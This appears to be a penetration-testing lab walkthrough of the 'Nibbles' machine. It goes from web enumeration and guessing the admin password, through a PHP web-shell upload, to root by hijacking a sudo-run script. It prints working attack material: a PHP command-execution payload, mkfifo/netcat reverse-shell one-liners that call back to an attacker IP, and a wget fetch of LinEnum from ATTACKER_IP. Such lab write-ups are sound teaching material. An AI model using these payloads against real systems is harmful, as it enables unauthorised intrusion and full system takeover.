Notice that every single Nmap command above utilizes the `-oA` flag.

As a professional penetration tester, getting into the habit of logging all your terminal outputs is critical. Proper note-taking prevents evidence loss and speeds up the final reporting phase. If a client ever experiences a network outage during your testing window and requests information about your activities, you must be able to provide detailed, time-stamped logs (like Nmap's `nibbles_initial_scan.nmap` files) to prove your scans did not cause the disruption.


# Web Footprinting & Iterative Enumeration (Nibbles)

Thorough web enumeration is rarely a single-step process. It requires pulling a thread—starting from a basic web page, uncovering hidden directories, finding version numbers, and piecing together context clues to bypass security mechanisms like IP blacklisting.

## 1. Technology Fingerprinting & Passive Leaks

When you first encounter a web application, fingerprinting tools like `whatweb` help identify the underlying server architecture:

```bash
whatweb 10.129.42.190
```

If automated tools only reveal basic server info (like Apache 2.4.18 on Ubuntu), you must manually inspect the application. Checking the raw HTML source code (`CTRL + U` in the browser or via `curl`) often reveals developer comments pointing to hidden infrastructure:

```bash
curl http://10.129.42.190
```

```bash
<b>Hello world!</b>
<!-- /nibbleblog/ directory. Nothing interesting here! -->
```

## 2. Deep Directory Enumeration & Version Hunting

Once a new path like `/nibbleblog/` is discovered, you must restart your enumeration cycle specifically on that directory using `gobuster`:

```bash
gobuster dir -u http://10.129.42.190/nibbleblog/ --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt
```

This reveals critical administrative paths (`/admin.php`) and informational files (`/README`). By fetching the `README` file, you can pinpoint the exact version of the CMS:

```bash
curl http://10.129.42.190/nibbleblog/README
```

_Result:_ **Version: v4.0.3**. A quick vulnerability search reveals that Nibbleblog 4.0.3 suffers from an authenticated file upload vulnerability, allowing for Remote Code Execution (RCE). The catch: you need valid administrator credentials to exploit it.

## 3. Exploiting Directory Listing & Configuration Files

Further directory brute-forcing reveals that directory listing is enabled on `/nibbleblog/content/private/`. Browsing this directory exposes internal XML configuration files.

If you are downloading or staging these sensitive XML configuration files locally on the target for backup before modifying them, remember to use the `-p` (preserve) flag with `cp` so they retain their exact original permissions and timestamps.

```bash
curl -s http://10.129.42.190/nibbleblog/content/private/users.xml | xmllint --format -
```

**Key Discoveries from XML Files:**

- **`users.xml`:** Confirms the username is `admin`. Crucially, it shows an active `<blacklist>` node tracking failed login IP addresses. This means automated brute-forcing tools like Hydra will simply get your IP banned.
    
- **`config.xml`:** Reveals the application name and site title is "Nibbles".
    

## 4. Contextual Password Guessing

When automated brute-forcing is off the table, rely on contextual guessing. Users frequently reuse company names, application names, or workspace titles as passwords. By pairing the confirmed username `admin` with the site title `nibbles`, you successfully authenticate into the `/admin.php` portal, opening the door to the RCE exploit.

CeWL - https://github.com/digininja/CeWL (Custom wordlist generator)
### 5. Post-Exploitation Preparation

Once you leverage those credentials to exploit the file upload vulnerability and catch a reverse shell, you will likely land as a low-privileged web user (e.g., `www-data`). Your enumeration mindset must instantly shift to the local system:

- **Pillaging Local Mail:** Because certain web applications or internal services might be configured to send notifications to local system users instead of external email addresses, checking the `/var/mail/` directory might reveal how other services interact with the system.
    
- **Surviving Restricted Shells:** If your exploit lands you inside a highly restricted Docker container or a legacy environment, modern conveniences like `vim` or `nano` will likely not be installed. You will be forced to use the ancient, bare-bones `vi` editor to edit configuration files or fix broken Python exploit scripts.
    
- **Sudo Misconfigurations:** Always check your `sudo -l` privileges. Both `vi` and `vim` are incredibly dangerous if a system administrator allows a low-privileged user to run them with `sudo`. If allowed, you can easily spawn a root shell by opening the editor and typing `:!/bin/sh`.

# Nibbles: From Admin Portal to Initial Foothold

Once you successfully authenticate into an administrative portal (like Nibbleblog), the objective shifts from enumeration to weaponization. You must find a feature—often intended for benign administrative tasks—that can be abused to execute arbitrary code on the underlying web server.

## 1. Authenticated Web Enumeration

Inside the CMS, systematically review all available administrative functions.

- **Publish & Manage:** Standard content creation. Generally safe, but sometimes vulnerable to Stored XSS.
    
- **Settings:** Confirmed the version (4.0.3), validating earlier enumeration.
    
- **Plugins:** This is where the highest risk of RCE typically resides. In Nibbleblog, the **My image** plugin allows users to upload image files.
    

When an application accepts file uploads without strictly verifying the file's internal contents and extension, it is prime real estate for a web shell.

## 2. Testing for Remote Code Execution (RCE)

Before throwing a complex reverse shell, test if the application will process raw PHP. Create a simple payload to execute a basic system command:

```bash
<?php system('id'); ?>
```

Upload this script through the "My image" plugin. The application will likely throw multiple PHP warnings (e.g., `imagecreatetruecolor(): Invalid image dimensions`) because the PHP engine is expecting image headers, not raw code. However, the file may still successfully write to the disk.

**Locating the Payload:** Recall the earlier directory brute-forcing results. We know the `/content/` directory exists. By navigating the internal structure (`/content/private/plugins/my_image/`), we locate the `image.php` file we just uploaded.

```bash
curl http://10.129.42.190/nibbleblog/content/private/plugins/my_image/image.php
```

_Output:_ `uid=1001(nibbler) gid=1001(nibbler) groups=1001(nibbler)`

The server executed the `id` command! You now have execution as the `nibbler` user.

## 3. Catching the Reverse Shell

To convert this limited web execution into an interactive terminal, we need to send a reverse shell payload back to our attack machine.

**Step 1: Set up the Listener** On your local Kali machine, open a Netcat listener:

```bash
nc -lvnp 9443
```

**Step 2: Craft the Payload** Modify your local PHP file to include a reliable Bash reverse shell one-liner, replacing `<ATTACKING IP>` with your VPN `tun0` address:

```bash
<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 9443 >/tmp/f"); ?>
```

Reverse shell cheatsheet: 
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md
- https://highon.coffee/blog/reverse-shell-cheat-sheet/

**Step 3: Upload and Execute** Upload the modified PHP file through the plugin again. Trigger it by browsing to the file's URL or using `curl`.

Your Netcat listener will catch the connection, dropping you into a raw shell.

## 4. TTY Stabilization & Post-Exploitation OPSEC

The initial Netcat shell is fragile. You lack tab completion, command history, and the ability to use interactive programs.

**Upgrading the Shell:** Attempt to spawn a pseudo-terminal using Python. If Python 2 is missing (`/bin/sh: 3: python: not found`), test for Python 3:

```bash
which python3
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Post-Exploitation Awareness:** Now that you have a stable shell as `nibbler` and have located files like `user.txt` and `personal.zip` in the home directory, apply standard penetration testing OPSEC and enumeration methodologies:

- **File Staging:** If you need to copy `personal.zip` or any sensitive configuration files to a staging directory for download, use the `-p` (preserve) flag with `cp` to ensure the files retain their exact original permissions and timestamps. If you find an interesting directory you want to copy entirely, use the `-r` (recursive) flag.
    
- **Operating in the Shell:** If you need to edit files or scripts, be aware that the original `vi` is ancient and bare-bones, but it is found on almost 100% of Unix/Linux systems. When you are on a restricted system where modern tools like `vim` or `nano` are missing, you will be forced to use `vi` to edit your files.
    
- **Privilege Escalation Hunting:** Immediately check your privileges with `sudo -l`. Both `vi` and `vim` are incredibly dangerous if a system administrator allows a low-privileged user to run them with `sudo`. If you are allowed to open a file via `sudo vi`, you can easily spawn a root shell by typing `:!/bin/sh` from within the editor.
    
- **Pillaging Local Mail:** Don't forget to check the `/var/mail/` directory (often symlinked to `/var/spool/mail/`) where local user emails are stored. Reading this local mail is often one of the easiest ways to discover hidden scheduled tasks, internal paths, or backup script executions. Administrators frequently use this space to send system alerts, which could leak hardcoded credentials from failing backup scripts.

# Privilege Escalation: From Local User to Root (Nibbles)

Once you establish a reverse shell connection as a low-privileged user (like `nibbler`), the final objective is to escalate your privileges to gain full administrative control (`root`). This phase relies heavily on local enumeration to uncover system misconfigurations, poorly secured scripts, or overly permissive `sudo` rights.

## 1. Automated Local Enumeration (LinEnum)

While you should always know how to check for misconfigurations manually (e.g., running `sudo -l`), automated enumeration scripts like `LinEnum.sh` rapidly scan the system and highlight high-probability escalation vectors.

**Transferring the Script to the Target:**

1. **Host the script:** On your local Kali attack machine, navigate to the directory containing `LinEnum.sh` and start a Python HTTP server.    
```
    sudo python3 -m http.server 8080
```    

2. **Download and execute:** On the compromised target machine, use `wget` to pull the script, make it executable, and run it.
```
    wget http://<ATTACKER_IP>:8080/LinEnum.sh
    chmod +x LinEnum.sh
    ./LinEnum.sh
```

**Analyzing the Output:** The script generates a massive amount of output, but the most critical finding appears under the `sudo` privileges section:

```
[+] We can sudo without supplying a password!
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

This output is the holy grail of privilege escalation. The administrator has explicitly configured the system to allow the `nibbler` user to execute the `monitor.sh` script as the `root` user, without ever prompting for a password.

### 2. Investigating the Vulnerable Script

The target script is located inside a ZIP archive in the `nibbler` user's home directory.

**Extracting the Archive:**

Bash

```
unzip personal.zip
cd personal/stuff/
```

**Analyzing the Script's Purpose:** Reading the script (`cat monitor.sh`) reveals it is a server health monitoring script sourced from `Tecmint.com`. Scripts of this nature are rarely run manually; they are almost always executed automatically on a schedule via a cron job.

- **Pro-Tip (Cron Enumeration):** By default, if a cron job executes and produces standard output or error, the cron daemon emails that output to the user who owns the job. Reading local mail in the `/var/mail/` directory is often one of the easiest ways to discover hidden scheduled tasks or execution errors related to scripts like this.
    

Checking the file permissions (`ls -la monitor.sh`) reveals that the `nibbler` user has full write access to the file. Because we can edit a file that we are allowed to execute as `root`, we can hijack its functionality.

### 3. Weaponization and OPSEC

Before modifying any operational scripts on a target, a professional penetration tester must secure a backup.

**Creating an Exact Backup:** If you need to copy sensitive files or scripts and ensure they retain their exact original permissions and timestamps, use the `cp` command with the `-p` (preserve) flag.

Bash

```
cp -p monitor.sh monitor.sh.bak
```

**Injecting the Payload:** We need to append a reverse shell one-liner to the script. We must strictly _append_ (`>>` or `tee -a`) rather than overwrite (`>`), so we do not break the script's original execution flow and alert administrators.

Using `echo` and `tee`:

Bash

```
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 8443 >/tmp/f' | tee -a monitor.sh
```

- **Alternative (Manual Editing):** If you prefer to edit the file manually, remember that modern editors like `vim` might be missing on stripped-down Linux systems. You must be prepared to use the ancient, ubiquitous `vi` editor to modify your exploit scripts.
    

### 4. Execution and Root Shell

With the payload successfully appended, set up a new Netcat listener on your Kali machine to catch the elevated connection:

Bash

```
nc -lvnp 8443
```

Execute the hijacked script on the target using `sudo`:

Bash

```
sudo /home/nibbler/personal/stuff/monitor.sh
```

Because of the `NOPASSWD` configuration, the execution is instantaneous. The script executes its normal monitoring commands, hits your reverse shell payload at the bottom, and fires a connection back to your machine as the `root` user:

Plaintext

```
connect to [10.10.14.2] from (UNKNOWN) [10.129.42.190] 47488
# id
uid=0(root) gid=0(root) groups=0(root)
```

You can now navigate to `/root/` and read the `root.txt` flag, completing the full compromise of the machine.